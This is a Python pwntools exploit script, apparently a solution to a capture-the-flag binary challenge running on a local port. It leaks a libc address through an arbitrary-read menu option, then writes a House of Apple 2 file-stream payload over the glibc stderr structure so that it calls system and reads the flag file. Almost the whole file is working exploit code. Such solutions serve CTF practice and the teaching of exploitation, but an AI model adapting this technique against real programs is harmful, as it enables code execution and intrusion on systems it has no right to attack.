import time
from pathlib import Path

from pwncli import io_file

from pwn import ELF, context, p64, remote

sleep = time.sleep

DISTRIB = Path(__file__).resolve().parent.parent / "distrib"

elf = ELF(str(DISTRIB / "main"))
libc = ELF(str(DISTRIB / "libc.so.6"))

context.terminal = ["tmux", "splitw", "-h"]
context.log_level = "debug"
context.binary = elf

p = remote("127.0.0.1", 22003)


def sla(x):
    return p.sendlineafter(b"> ", x)


def sa(x):
    return p.sendafter(b"> ", x)


def arbread(addr):
    sla(b"1")
    sa(p64(addr))
    q = p.recvline().split(b": ")[1].split(b"[")[0].decode()[:-4]
    return int(bytes.fromhex(q)[::-1].hex(), 16)


def arbwrite(addr, data):
    sla(b"2")
    sa(p64(addr))
    sleep(0.1)
    sa(data)


leak = arbread(elf.got["puts"])
libc.address = leak - libc.sym["puts"]
print(hex(leak), hex(libc.address))

file = io_file.IO_FILE_plus_struct()
payload = file.house_of_apple2_execmd_when_do_IO_operation(
    libc.sym["_IO_2_1_stderr_"], libc.sym["_IO_wfile_jumps"], libc.sym["system"]
)

for i in range(0, 0xE0, 0x08):
    arbwrite(libc.sym["_IO_2_1_stderr_"] + i, payload[i : i + 0x08])

p.sendline("xxcat flag.txt")
p.interactive()
